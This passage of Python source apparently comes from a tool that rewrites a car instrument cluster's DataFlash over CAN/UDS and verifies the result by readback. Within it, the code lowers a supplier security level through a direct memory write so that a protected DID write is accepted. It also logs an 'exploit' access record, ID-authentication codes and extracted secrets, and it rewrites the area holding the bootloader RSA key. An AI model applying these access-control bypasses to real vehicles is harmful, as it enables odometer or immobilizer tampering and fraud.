                    and ref_clean_df[: lay["base"]] == cand_clean_df[: lay["base"]]
                    and ref_mask[: lay["base"]] == cand_mask[: lay["base"]]
                ):
                    live_blocks_est, live_latest_ids = eel_parse_pool(lay, ref_clean_df, ref_mask)
                    cand_blocks_est, cand_latest_ids = eel_parse_pool(cand_lay, cand_clean_df, cand_mask)
                    if (
                        any(b["state"] == "active" for b in live_blocks_est)
                        and any(b["state"] == "active" for b in cand_blocks_est)
                        and live_latest_ids
                        and set(live_latest_ids).issubset(set(cand_latest_ids))
                    ):
                        can_smart_restore_pool = True
            # Over D-PDU (VAS 6154 / VNCI), restoring a saved backup onto a cluster whose active EEL ring rotated
            # otherwise rewrites hundreds of rotated VB blocks for minutes; when the live EEL pool is healthy and
            # carries no extra IDs, smart EEL append + tail update restores 100% of logical records & tail bytes
            # in seconds without erasing existing active VBs. When the live EEL pool is degraded/wedged from an
            # interrupted write, force full blank-checked diff so collided VBs are erased and healed completely.
            allow_smart_mode = (not live_pool_degraded) and (
                (not full_rewrite)
                or (link.interface not in FPKE_NATIVE_INTERFACES and can_smart_restore_pool)
            )
            can_smart_append_without_base = can_smart_restore_pool and bool(eel_updates)
            ref_pool_same = (
                ref_clean_df[:pool_end] == cand_clean_df[:pool_end] and ref_mask[:pool_end] == cand_mask[:pool_end]
            )
            has_eel_append = (
                allow_smart_mode
                and bool(eel_updates)
                and (
                    bool(change_summary.get("eel_pool_append_only") or change_summary.get("is_pure_eel_update"))
                    or ref_pool_same
                    or can_smart_append_without_base
                )
            )
            eel_pool_unchanged = (
                allow_smart_mode
                and (not eel_updates)
                and (ref_pool_same or can_smart_restore_pool)
            )
            tail_diff_128_offsets = [
                off
                for off in range(pool_end, FPKE_DFLASH_ICUS_OFFSET, 128)
                if ref_clean_df[off : off + 128] != cand_clean_df[off : off + 128]
                or ref_mask[off : off + 128] != cand_mask[off : off + 128]
            ]
            use_smart_eel = has_eel_append and not tail_diff_128_offsets
            use_smart_tail = eel_pool_unchanged and bool(tail_diff_128_offsets)
            use_smart_both = has_eel_append and bool(tail_diff_128_offsets)
            use_smart_noop = allow_smart_mode and can_smart_restore_pool and not eel_updates and not tail_diff_128_offsets
            warned_large_vnci = False
            have_full_hw_mask = False
            live_mask = bytearray()

            if use_smart_noop:
                # Verify `head_vb` via hardware Blank-Check before skipping writes on D-PDU / J2534 so a torn record
                # without an `EEL_MARK` DRP header in `VB_head`'s free gap is never missed.
                blocks_noop, _ = eel_parse_pool(lay, live_est_df, live_est_mask)
                active_noop = [b for b in blocks_noop if b["state"] == "active"]
                if active_noop:
                    active_nums_noop = {b["vb"] for b in active_noop}
                    rs_noop = 0
                    if 0 in active_nums_noop and (n_vb - 1) in active_nums_noop and len(active_nums_noop) < n_vb:
                        rs_noop = n_vb - 1
                        while ((rs_noop - 1) % n_vb) in active_nums_noop:
                            rs_noop = (rs_noop - 1) % n_vb
                    head_noop = max(active_noop, key=lambda b: (b["ec"] or 0, (b["vb"] - rs_noop) % n_vb))["vb"]
                    h_off = lay["base"] + head_noop * vb_sz
                    bc_h, mask_h = fpke_read_dflash_blank_checked(
                        link, offset=h_off, length=vb_sz, cpu_dflash=None, reporter=reporter
                    )
                    chk_df_mut = bytearray(live_est_df)
                    chk_mask_mut = bytearray(live_est_mask)
                    chk_df_mut[h_off : h_off + vb_sz] = bc_h
                    chk_mask_mut[h_off : h_off + vb_sz] = mask_h
                    if _is_live_eel_pool_degraded(
                        lay,
                        bytes(chk_df_mut),
                        chk_mask_mut,
                        deg_ref_df,
                        deg_ref_mask,
                        hw_checked_vbs={head_noop},
                    ):
                        use_smart_noop = False

            smart_fell_back_to_full = False
            if use_smart_noop:
                write_mode = "smart_eel_append"
                block_jobs = []
            elif use_smart_eel or use_smart_tail or use_smart_both:
                if use_smart_both:
                    write_mode = "smart_eel_and_tail"
                elif use_smart_eel:
                    write_mode = "smart_eel_append"
                else:
                    write_mode = "smart_tail_update"

                hw_scanned_vbs: set[int] = set()
                if link.interface in FPKE_NATIVE_INTERFACES:
                    # Single 64 KiB FACI Blank-Check pass (~6.5 s): faster than multiple applet round-trips and
                    # guarantees Dflash_before.bin + all 28 VBs carry exact hardware BCST.
                    live_clean_df, live_mask = fpke_read_dflash_blank_checked(
                        link,
                        offset=0,
                        length=FPKE_DFLASH_SIZE,
                        cpu_dflash=dflash_before_raw,
                        reporter=reporter,
                    )
                    live_clean_df, live_mask = _refresh_rotated_eel_vbs(
                        link,
                        lay,
                        live_est_mask,
                        live_clean_df,
                        live_mask,
                        reporter=reporter,
                    )
                    have_full_hw_mask = True
                    hw_scanned_vbs = set(range(n_vb))
                    dflash_before = live_clean_df
                    atomic_write(before_path, dflash_before)
                    live_clean_mut = bytearray(live_clean_df)
                    live_mask_mut = bytearray(live_mask)
                    blocks_live, _ = eel_parse_pool(lay, live_clean_df, live_mask)
                    if (use_smart_eel or use_smart_both) and not any(b["state"] == "active" for b in blocks_live):
                        raise RuntimeError("No active EEL virtual blocks found in live DataFlash pool")
                    scanned_eel_offsets: set[int] = (
                        set(range(lay["base"], pool_end, 64)) if (use_smart_eel or use_smart_both) else set()
                    )
                    scanned_tail_offsets: set[int] = {
                        o for t_off in tail_diff_128_offsets for o in (t_off, t_off + 64)
                    }
                else:
                    live_clean_df, live_mask = normalize_fpke_dflash_for_faci(dflash_before_raw, eff_cflash)
                    live_clean_mut = bytearray(live_clean_df)
                    live_mask_mut = bytearray(live_mask)
                    scanned_eel_offsets = set()
                    scanned_tail_offsets = set()

                    if use_smart_eel or use_smart_both:
                        blocks_live, _ = eel_parse_pool(lay, live_clean_df, live_mask)
                        active_nums = {b["vb"] for b in blocks_live if b["state"] == "active"}
                        ring_start = 0
                        if 0 in active_nums and (n_vb - 1) in active_nums and len(active_nums) < n_vb:
                            ring_start = n_vb - 1
                            while ((ring_start - 1) % n_vb) in active_nums:
                                ring_start = (ring_start - 1) % n_vb
                        active_sorted = sorted(
                            (b for b in blocks_live if b["state"] == "active"),
                            key=lambda blk: (blk["ec"] or 0, (blk["vb"] - ring_start) % n_vb),
                        )
                        if not active_sorted:
                            raise RuntimeError("No active EEL virtual blocks found in live DataFlash pool")
                        head_vb = active_sorted[-1]["vb"]
                        scan_vbs = [head_vb, (head_vb + 1) % n_vb, (head_vb + 2) % n_vb]
                        for v_idx in scan_vbs:
                            vb_off = lay["base"] + v_idx * vb_sz
                            bc_slice, bc_mask = fpke_read_dflash_blank_checked(
                                link,
                                offset=vb_off,
                                length=vb_sz,
                                cpu_dflash=None,
                                reporter=reporter,
                            )
                            live_clean_mut[vb_off : vb_off + vb_sz] = bc_slice
                            live_mask_mut[vb_off : vb_off + vb_sz] = bc_mask
                            hw_scanned_vbs.add(v_idx)
                            for bo in range(vb_off, vb_off + vb_sz, 64):
                                scanned_eel_offsets.add(bo)
                        blocks_live, _ = eel_parse_pool(lay, bytes(live_clean_mut), live_mask_mut)
                        # If hardware Blank-Check revealed `(head_vb + 1)` is also active, scan the whole pool so we
                        # never overwrite a live VB.
                        if blocks_live[(head_vb + 1) % n_vb]["state"] == "active":
                            full_bc_df, full_bc_mask = fpke_read_dflash_blank_checked(
                                link,
                                offset=lay["base"],
                                length=n_vb * vb_sz,
                                cpu_dflash=dflash_before_raw,
                                reporter=reporter,
                            )
                            live_clean_mut[lay["base"] : pool_end] = full_bc_df
                            live_mask_mut[lay["base"] : pool_end] = full_bc_mask
                            refreshed_df, refreshed_mask = _refresh_rotated_eel_vbs(
                                link,
                                lay,
                                live_est_mask,
                                bytes(live_clean_mut),
                                live_mask_mut,
                                reporter=reporter,
                            )
                            live_clean_mut[:] = refreshed_df
                            live_mask_mut[:] = refreshed_mask
                            hw_scanned_vbs = set(range(n_vb))
                            scanned_eel_offsets = set(range(lay["base"], pool_end, 64))
                            blocks_live, _ = eel_parse_pool(lay, bytes(live_clean_mut), live_mask_mut)

                    if use_smart_tail or use_smart_both:
                        for t_off in tail_diff_128_offsets:
                            bc_slice, bc_mask = fpke_read_dflash_blank_checked(
                                link,
                                offset=t_off,
                                length=128,
                                cpu_dflash=None,
                                reporter=reporter,
                            )
                            live_clean_mut[t_off : t_off + 128] = bc_slice
                            live_mask_mut[t_off : t_off + 128] = bc_mask
                            scanned_tail_offsets.add(t_off)
                            scanned_tail_offsets.add(t_off + 64)

                    dflash_before = bytes(live_clean_mut)
                    atomic_write(before_path, dflash_before)

                if (use_smart_eel or use_smart_both) and _is_live_eel_pool_degraded(
                    lay,
                    bytes(live_clean_mut),
                    live_mask_mut,
                    deg_ref_df,
                    deg_ref_mask,
                    hw_checked_vbs=hw_scanned_vbs,
                ):
                    smart_fell_back_to_full = True
                else:
                    live_clean_df = bytes(live_clean_mut)
                    live_mask = live_mask_mut
                    target_clean_mut = bytearray(live_clean_df)
                    target_mask_mut = bytearray(live_mask)

                    if use_smart_eel or use_smart_both:
                        synth_before_mask = eel_faci_word_mask(lay, live_clean_df)
                        appended_df = eel_append_records(live_clean_df, eel_updates, eff_cflash)
                        eel_target_clean, eel_target_mask = normalize_fpke_dflash_for_faci(appended_df, eff_cflash)
                        blocks_after, _ = eel_parse_pool(lay, eel_target_clean, eel_target_mask)
                        newly_activated_vbs = {
                            v_idx
                            for v_idx in range(n_vb)
                            if blocks_live[v_idx]["state"] != "active" and blocks_after[v_idx]["state"] == "active"
                        }
                        # Check if rollover touched any VB outside `scanned_eel_offsets` and blank-check it as well
                        for v_idx in range(n_vb):
                            vb_off = lay["base"] + v_idx * vb_sz
                            if vb_off in scanned_eel_offsets:
                                continue
                            if (
                                v_idx in newly_activated_vbs
                                or eel_target_clean[vb_off : vb_off + vb_sz] != live_clean_df[vb_off : vb_sz + vb_off]
                                or eel_target_mask[vb_off : vb_off + vb_sz] != synth_before_mask[vb_off : vb_off + vb_sz]
                            ):
                                bc_slice, bc_mask = fpke_read_dflash_blank_checked(
                                    link,
                                    offset=vb_off,
                                    length=vb_sz,
                                    cpu_dflash=None,
                                    reporter=reporter,
                                )
                                live_clean_mut[vb_off : vb_off + vb_sz] = bc_slice
                                live_mask_mut[vb_off : vb_off + vb_sz] = bc_mask
                                target_clean_mut[vb_off : vb_off + vb_sz] = bc_slice
                                target_mask_mut[vb_off : vb_off + vb_sz] = bc_mask
                                for bo in range(vb_off, vb_off + vb_sz, 64):
                                    scanned_eel_offsets.add(bo)
                        live_clean_df = bytes(live_clean_mut)
                        live_mask = live_mask_mut
                        dflash_before = live_clean_df
                        atomic_write(before_path, dflash_before)
                        # Apply all newly added, newly erased (invalid VB rollover), or modified EEL words while
                        # preserving exact hardware BCST on untouched words inside already-active VBs.
                        for bo in scanned_eel_offsets:
                            v_idx = (bo - lay["base"]) // vb_sz
                            in_new_vb = v_idx in newly_activated_vbs
                            for w in range(16):
                                pos = bo + w * 4
                                before_prog = any(synth_before_mask[pos : pos + 4])
                                after_prog = any(eel_target_mask[pos : pos + 4])
                                word_changed = in_new_vb or (before_prog != after_prog) or (
                                    after_prog and eel_target_clean[pos : pos + 4] != live_clean_df[pos : pos + 4]
                                )
                                if word_changed:
                                    target_mask_mut[pos : pos + 4] = eel_target_mask[pos : pos + 4]
                                    target_clean_mut[pos : pos + 4] = eel_target_clean[pos : pos + 4]

                    if use_smart_tail or use_smart_both:
                        # Treat .FBL_RSAKEY (0xED00..0xED7F) as an atomic 128-byte logical field if any byte in it changed,
                        # while preserving exact hardware BCST on untouched words elsewhere in scanned tail slices so
                        # CPU-read floating-gate noise in erased cells is never programmed.
                        rsa_off = FPKE_DFLASH_FBL_RSAKEY_OFFSET
                        rsa_end = rsa_off + FPKE_DFLASH_FBL_RSAKEY_SIZE
                        rsa_changed = (
                            ref_clean_df[rsa_off:rsa_end] != cand_clean_df[rsa_off:rsa_end]
                            or ref_mask[rsa_off:rsa_end] != cand_mask[rsa_off:rsa_end]
                        )
                        for t_off in tail_diff_128_offsets:
                            for pos in range(t_off, t_off + 128, 4):
                                in_changed_rsa = rsa_changed and (rsa_off <= pos < rsa_end)
                                word_changed = (
                                    ref_clean_df[pos : pos + 4] != cand_clean_df[pos : pos + 4]
                                    or ref_mask[pos : pos + 4] != cand_mask[pos : pos + 4]
                                )
                                if in_changed_rsa or word_changed:
                                    target_clean_mut[pos : pos + 4] = cand_clean_df[pos : pos + 4]
                                    target_mask_mut[pos : pos + 4] = cand_mask[pos : pos + 4]

                    target_clean_df = bytes(target_clean_mut)
                    target_mask = target_mask_mut
                    scanned_blk_offsets = scanned_eel_offsets | scanned_tail_offsets
                    block_jobs = _build_faci_block_jobs(
                        live_clean_df,
                        live_mask,
                        target_clean_df,
                        target_mask,
                        vb_size=vb_sz,
                        pool_end=pool_end,
                        only_offsets=scanned_blk_offsets,
                    )

            if smart_fell_back_to_full or (not use_smart_noop and not (use_smart_eel or use_smart_tail or use_smart_both)):
                write_mode = "full_blank_checked_diff"
                target_clean_df, target_mask = normalize_fpke_dflash_for_faci(cand_bytes, eff_cflash)
                if not have_full_hw_mask:
                    # The CPU-read backup already tells how many blocks change: guard/warn before the 64 KB blank-check
                    est_clean_df, est_mask = normalize_fpke_dflash_for_faci(dflash_before_raw, eff_cflash)
                    est_job_cnt = len(_build_faci_block_jobs(
                        est_clean_df, est_mask, target_clean_df, target_mask, vb_size=vb_sz, pool_end=pool_end
                    ))
                    _refuse_slow_adapter_write(link.interface, est_job_cnt, reporter=reporter)
                    warned_large_vnci = link.interface == "dpdu" and est_job_cnt > FPKE_SLOW_ADAPTER_MAX_BLOCKS
                    fd30_stopped_eel = False
                    if bool(access_info.get("eel_formatted")):
                        # After `2E FD 30 00` reboot, firmware starts R_EEL and writes runtime records in background.
                        # `2E FD 30 42` formats `0x0000..0xDFFF` in-session without reboot and stops R_EEL until SWRESA.
                        # Note: DID `FD30` checks Supplier Level 7 (`[level_addr] == 7`) and returns `7F 2E 33` at Level 8.
                        lvl_addr_fd30 = int(_resolve_link_profile(link)["level_address"])
                        lowered_to_7 = False
                        try:
                            try:
                                link.request_uds(
                                    b"\x2e\xfd\x30\x42",
                                    0x6E,
                                    timeout=6.0,
                                    allow_pending=True,
                                    max_pending=28.0,
                                )
                                fd30_stopped_eel = True
                            except UdsNegativeResponse as exc_fd30_s3:
                                if exc_fd30_s3.sid == 0x2E and exc_fd30_s3.nrc == 0x33:
                                    fpke_write_memory_0x3d(link, lvl_addr_fd30, b"\x07", timeout=1.5)
                                    lowered_to_7 = True
                                    link.request_uds(
                                        b"\x2e\xfd\x30\x42",
                                        0x6E,
                                        timeout=6.0,
                                        allow_pending=True,
                                        max_pending=28.0,
                                    )
                                    fd30_stopped_eel = True
                        except Exception:
                            pass
                        finally:
                            if lowered_to_7:
                                with contextlib.suppress(Exception):
                                    fpke_write_memory_0x3d(link, lvl_addr_fd30, b"\x08", timeout=1.5)
                    live_clean_df, live_mask = fpke_read_dflash_blank_checked(
                        link,
                        offset=0,
                        length=FPKE_DFLASH_SIZE,
                        cpu_dflash=dflash_before_raw,
                        reporter=reporter,
                    )
                    if fd30_stopped_eel:
                        clean_mut = bytearray(live_clean_df)
                        for bo in range(lay["base"], min(pool_end, FPKE_DFLASH_SIZE), 64):
                            if any(live_mask[bo : bo + 64]):
                                raw_64 = fpke_read_memory_0x23(link, FPKE_DFLASH_ADDR + bo, 64)
                                for w in range(16):
                                    pos = bo + w * 4
                                    clean_mut[pos : pos + 4] = (
                                        raw_64[w * 4 : w * 4 + 4] if any(live_mask[pos : pos + 4]) else b"\xff\xff\xff\xff"
                                    )
                        live_clean_df = bytes(clean_mut)
                    else:
                        live_clean_df, live_mask = _refresh_rotated_eel_vbs(
                            link,
                            lay,
                            est_mask,
                            live_clean_df,
                            live_mask,
                            reporter=reporter,
                        )
                        dflash_before = live_clean_df
                        atomic_write(before_path, dflash_before)
                    have_full_hw_mask = True
                # `.bin` backups do not encode RV40F BCST for `0xFFFFFFFF` words in the static non-EEL tail
                # (`0xE000..0xF7FF`, e.g. `.BOLO_SHARED` `0xED80..0xEDBF`). Preserve factory-programmed (`BCST == 1`)
                # `0xFFFFFFFF` words whenever target also wants `0xFFFFFFFF` so untouched tail blocks are never erased
                # to floating-gate noise.
                for pos in range(pool_end, FPKE_DFLASH_ICUS_OFFSET, 4):
                    if (
                        target_clean_df[pos : pos + 4] == b"\xff\xff\xff\xff"
                        and not any(target_mask[pos : pos + 4])
                        and any(live_mask[pos : pos + 4])
                        and live_clean_df[pos : pos + 4] == b"\xff\xff\xff\xff"
                    ):
                        target_mask[pos : pos + 4] = b"\xff\xff\xff\xff"
                block_jobs = _build_faci_block_jobs(
                    live_clean_df,
                    live_mask,
                    target_clean_df,
                    target_mask,
                    vb_size=vb_sz,
                    pool_end=pool_end,
                )

            _refuse_slow_adapter_write(
                link.interface,
                len(block_jobs),
                reporter=NULL_REPORTER if warned_large_vnci else reporter,
            )

            # Step 4: Uninterruptible FACI Erase/Program
            reporter.step(
                4,
                total_steps,
                tr("can.fpke.writing_dataflash_block_jobs_count_64_b", block_jobs_count=len(block_jobs)),
            )
            if block_jobs:
                reporter.info(
                    tr("can.fpke.hardware_dataflash_write_rv40f_faci_progress_do")
                )
                with reporter.uninterruptible():
                    write_stats = fpke_write_dflash_blocks_in_session(link, block_jobs, reporter=reporter)
                link._dflash_write_committed = True
            else:
                write_stats = {
                    "blocks_written": 0,
                    "blocks_erased": 0,
                    "words_programmed": 0,
                    "busy_retries": 0,
                    "ram_restored": True,
                }
                reporter.info(
                    tr("can.fpke.all_target_data_already_present_cluster_dataflash")
                )

            # Step 5: Hardware Blank-Check & Full 64 KB Readback Verification
            reporter.step(
                5,
                total_steps,
                tr("can.fpke.readback_byte_byte_dataflash_verification"),
            )
            skipped_icus_set = {int(x) for x in (write_stats.get("skipped_icus_offsets") or ())}
            final_jobs_by_off: dict[int, dict[str, Any]] = {}
            for j in block_jobs:
                bo_j = int(j["blk_off"])
                if bo_j not in skipped_icus_set:
                    final_jobs_by_off[bo_j] = j
            verified_pages: set[int] = {bo & ~0x7F for bo in final_jobs_by_off}
            verified_page_masks: dict[int, bytes] = {}
            sorted_vpages = sorted(verified_pages)
            vpage_runs: list[tuple[int, int]] = []
            for p_off in sorted_vpages:
                if vpage_runs and p_off == vpage_runs[-1][0] + vpage_runs[-1][1] and vpage_runs[-1][1] < 4096:
                    vpage_runs[-1] = (vpage_runs[-1][0], vpage_runs[-1][1] + 128)
                else:
                    vpage_runs.append((p_off, 128))
            for run_off, run_len in vpage_runs:
                run_slice, run_mask = fpke_read_dflash_blank_checked(
                    link,
                    offset=run_off,
                    length=run_len,
                    cpu_dflash=None,
                    reporter=reporter,
                )
                for page_off in range(run_off, run_off + run_len, 128):
                    rel_p = page_off - run_off
                    rb_slice = run_slice[rel_p : rel_p + 128]
                    rb_mask = run_mask[rel_p : rel_p + 128]
                    verified_page_masks[page_off] = bytes(rb_mask)
                    for bo, j in sorted(final_jobs_by_off.items()):
                        if not (page_off <= bo < page_off + 128):
                            continue
                        rel_bo = bo - page_off
                        got_64 = rb_slice[rel_bo : rel_bo + 64]
                        exp_64 = bytes(j["data"])
                        got_m16 = sum((1 << w) for w in range(16) if any(rb_mask[rel_bo + w * 4 : rel_bo + w * 4 + 4]))
                        exp_m16 = int(j["target_mask16"])
                        if got_64 != exp_64 or got_m16 != exp_m16:
                            heal_job = {
                                "blk_off": bo,
                                "do_erase": True,
                                "prog_mask": exp_m16,
                                "target_mask16": exp_m16,
                                "data": exp_64,
                            }
                            with reporter.uninterruptible():
                                heal_stats = fpke_write_dflash_blocks_in_session(link, [heal_job], reporter=reporter)
                            write_stats["blocks_erased"] = int(write_stats.get("blocks_erased", 0)) + int(
                                heal_stats.get("blocks_erased", 0)
                            )
                            rb_slice, rb_mask = fpke_read_dflash_blank_checked(
                                link,
                                offset=page_off,
                                length=128,
                                cpu_dflash=None,
                                reporter=reporter,
                            )
                            verified_page_masks[page_off] = bytes(rb_mask)
                            got_64 = rb_slice[rel_bo : rel_bo + 64]
                            got_m16 = sum((1 << w) for w in range(16) if any(rb_mask[rel_bo + w * 4 : rel_bo + w * 4 + 4]))
                        if got_64 != exp_64 or got_m16 != exp_m16:
                            raise RuntimeError(
                                tr(
                                    "can.fpke.dataflash_block_verification_failed_0x_bo_bcst",
                                    bo=f'{bo:04X}',
                                    got_m16=f'{got_m16:04X}',
                                    exp_m16=f'{exp_m16:04X}',
                                )
                            )

            dflash_readback_raw, readback_meta = _read_verified_dflash(
                link,
                use_stream=False,
                label="DataFlash (verify)",
                reporter=reporter,
            )
            if write_mode == "full_blank_checked_diff" and link.interface in FPKE_NATIVE_INTERFACES:
                late_pages: set[int] = set()
                for pos in range(lay["base"], min(pool_end, FPKE_DFLASH_SIZE), 4):
                    if not any(target_mask[pos : pos + 4]) and dflash_readback_raw[pos : pos + 4] == b"\x55\x55\x55\x55":
                        late_pages.add(pos & ~0x7F)
                if late_pages:
                    rb_raw_mut = bytearray(dflash_readback_raw)
                    for page_off in sorted(late_pages):
                        p_slice, p_mask = fpke_read_dflash_blank_checked(
                            link,
                            offset=page_off,
                            length=128,
                            cpu_dflash=bytes(rb_raw_mut),
                            reporter=reporter,
                        )
                        late_heals: list[dict[str, Any]] = []
                        for bo in (page_off, page_off + 64):
                            rel_bo = bo - page_off
                            got_64 = p_slice[rel_bo : rel_bo + 64]
                            exp_64 = target_clean_df[bo : bo + 64]
                            got_m16 = sum(
                                (1 << w) for w in range(16) if any(p_mask[rel_bo + w * 4 : rel_bo + w * 4 + 4])
                            )
                            exp_m16 = sum((1 << w) for w in range(16) if any(target_mask[bo + w * 4 : bo + w * 4 + 4]))
                            if got_64 != exp_64 or got_m16 != exp_m16:
                                late_heals.append(
                                    {
                                        "blk_off": bo,
                                        "do_erase": True,
                                        "prog_mask": exp_m16,
                                        "target_mask16": exp_m16,
                                        "data": exp_64,
                                    }
                                )
                        if late_heals:
                            with reporter.uninterruptible():
                                heal_stats = fpke_write_dflash_blocks_in_session(link, late_heals, reporter=reporter)
                            write_stats["blocks_erased"] = int(write_stats.get("blocks_erased", 0)) + int(
                                heal_stats.get("blocks_erased", 0)
                            )
                            p_slice, p_mask = fpke_read_dflash_blank_checked(
                                link,
                                offset=page_off,
                                length=128,
                                cpu_dflash=None,
                                reporter=reporter,
                            )
                            rb_raw_mut[page_off : page_off + 128] = p_slice
                            verified_page_masks[page_off] = bytes(p_mask)
                    dflash_readback_raw = bytes(rb_raw_mut)
            if have_full_hw_mask and len(live_mask) == FPKE_DFLASH_SIZE:
                post_mask = bytearray(live_mask)
                for page_off, p_mask in verified_page_masks.items():
                    post_mask[page_off : page_off + 128] = p_mask
                with contextlib.suppress(Exception):
                    rb_lay = fpke_eel_layout(eff_cflash, dflash_readback_raw)
                    rb_vb_sz = int(rb_lay["vb"])
                    rb_n_vb = int(rb_lay["n_vb"])
                    rb_base = int(rb_lay["base"])
                    rb_pool_end = rb_base + rb_n_vb * rb_vb_sz
                    synth_rb_mask = eel_faci_word_mask(rb_lay, dflash_readback_raw)
                    pre_blocks, _ = eel_parse_pool(rb_lay, dflash_before, live_mask)
                    rb_blocks, _ = eel_parse_pool(rb_lay, dflash_readback_raw, synth_rb_mask)
                    for v_idx in range(min(len(pre_blocks), len(rb_blocks))):
                        v_off = rb_base + v_idx * rb_vb_sz
                        if (
                            rb_blocks[v_idx]["state"] == "prepared"
                            and pre_blocks[v_idx]["state"] != "prepared"
                            and not any(v_off <= p_off < v_off + rb_vb_sz for p_off in verified_page_masks)
                        ):
                            post_mask[v_off : v_off + rb_vb_sz] = synth_rb_mask[v_off : v_off + rb_vb_sz]
                    for pos in range(rb_base, min(rb_pool_end, FPKE_DFLASH_SIZE), 4):
                        if any(synth_rb_mask[pos : pos + 4]) and not any(post_mask[pos : pos + 4]):
                            post_mask[pos : pos + 4] = b"\xff\xff\xff\xff"
                clean_rb = bytearray(dflash_readback_raw)
                for pos in range(0, FPKE_DFLASH_SIZE, 4):
                    if not any(post_mask[pos : pos + 4]):
                        clean_rb[pos : pos + 4] = b"\xff\xff\xff\xff"
                dflash_readback = bytes(clean_rb)
            else:
                try:
                    dflash_readback = _apply_dflash_hardware_blank_check(
                        link,
                        dflash_readback_raw,
                        readback_meta,
                        cflash_bytes=eff_cflash,
                        reporter=reporter,
                    )
                except RuntimeError as bc_exc:
                    if "BUSY" not in str(bc_exc) and "42555359" not in str(bc_exc):
                        raise
                    norm_rb, norm_mask = normalize_fpke_dflash_for_faci(dflash_readback_raw, eff_cflash)
                    clean_rb = bytearray(norm_rb)
                    # Clean untouched non-EEL tail words that were blank in both reference/candidate masks so CPU-read
                    # floating-gate noise in erased tail blocks is never saved as programmed data.
                    for pos in range(pool_end, FPKE_DFLASH_ICUS_OFFSET, 4):
                        if (pos & ~0x7F) in verified_page_masks:
                            continue
                        if not any(cand_mask[pos : pos + 4]) and not any(ref_mask[pos : pos + 4]):
                            clean_rb[pos : pos + 4] = b"\xff\xff\xff\xff"
                    for page_off, p_mask in verified_page_masks.items():
                        for pos in range(page_off, page_off + 128, 4):
                            if any(p_mask[pos - page_off : pos - page_off + 4]):
                                clean_rb[pos : pos + 4] = dflash_readback_raw[pos : pos + 4]
                            else:
                                clean_rb[pos : pos + 4] = b"\xff\xff\xff\xff"
                    dflash_readback = bytes(clean_rb)
            atomic_write(readback_path, dflash_readback)
            atomic_write(dflash_path, dflash_readback)

            # Verify every updated EEL record in the full 64 KB readback image
            lay_rb = fpke_eel_layout(eff_cflash, dflash_readback)
            for ident, expected_rec in eel_updates.items():
                got_rec, got_src = eel_read_record_any(lay_rb, dflash_readback, ident)
                if got_src.get("generation") != "current" or got_rec != expected_rec:
                    raise RuntimeError(
                        tr("can.fpke.post_write_verification_failed_eel_record_0x", ident=f'{ident:02X}')
                    )

            link._active_idauth_idcode = None
            idst_relock = fpke_idauth(link, b"\x00" * 16)
            idauth_unlocked = False

            # Step 6: Immediate SWRESA hardware reset so R_EEL_Startup + NvM_ReadAll loads new records into RAM
            reset_info: dict[str, Any] | None = None
            if reset_after and (int(write_stats.get("blocks_written", 0)) > 0 or full_rewrite):
                reporter.step(
                    6,
                    total_steps,
                    tr("can.fpke.hardware_cluster_reset_swresa_live_ram_verification"),
                )
                reset_info = fpke_trigger_swresa_reset(link, wake_seconds=eff_wake, reporter=reporter)

            prof = _resolve_link_profile(link)
            readback_secrets = analyze_fpke_dflash(dflash_readback, eff_cflash)
            elapsed_s = round(time.monotonic() - started, 3)
            report: dict[str, Any] = {
                "ok": True,
                "target": prof["target_label"],
                "sw_profile": prof["name"],
                "timestamp_utc": datetime.now(timezone.utc).isoformat(),
                "port": port,
                "interface": interface,
                "via_gateway": bool(via_gateway or bridged or link.via_gateway),
                "gateway_bridged": bool(bridged),
                "mode": write_mode,
                "elapsed_s": elapsed_s,
                "blocks_written": write_stats["blocks_written"],
                "blocks_erased": write_stats["blocks_erased"],
                "words_programmed": write_stats["words_programmed"],
                "busy_retries": write_stats["busy_retries"],
                "changed_eel_ids": change_summary["changed_eel_ids"],
                "short_summary": change_summary["short_summary"],
                "summary_lines": change_summary["lines"],
                "dflash_before_sha256": hashlib.sha256(dflash_before).hexdigest(),
                "dflash_readback_sha256": hashlib.sha256(dflash_readback).hexdigest(),
                "dflash_before_path": str(before_path),
                "dflash_readback_path": str(readback_path),
                "dflash_path": str(dflash_path),
                "extra_path": str(extra_path),
                "session_dir": str(out_dir),
                "exploit": access_info,
                "idauth": {
                    "candidate_idcode": candidate_idcode.hex(),
                    "accepted": True,
                    "idst_before": idst_before.hex(),
                    "idst_after_idcode": idst_after.hex(),
                    "idst_after_relock": idst_relock.hex(),
                },
                "extra_area": extra_info,
                "extra": extra_meta,
                "before_read": before_meta,
                "readback_read": readback_meta,
                "secrets": readback_secrets,
                "reset": reset_info,
                "ident": (reset_info or {}).get("ident_after") or [],
            }
            atomic_write(report_path, (json.dumps(report, indent=2, ensure_ascii=False) + "\n").encode("utf-8"))
            reporter.success(
                tr(
                    "can.fpke.dataflash_write_completed_verified_blocks_written",
                    blocks_written=write_stats['blocks_written'],
                    blocks_erased=write_stats['blocks_erased'],
                    elapsed_s=f'{elapsed_s:.1f}',
                )
            )
            return report
        finally:
            link._active_idauth_idcode = None
            if idauth_unlocked:
                with contextlib.suppress(Exception):
                    fpke_idauth(link, b"\x00" * 16)
            with contextlib.suppress(Exception):
                link.save_can_log(can_log_path)
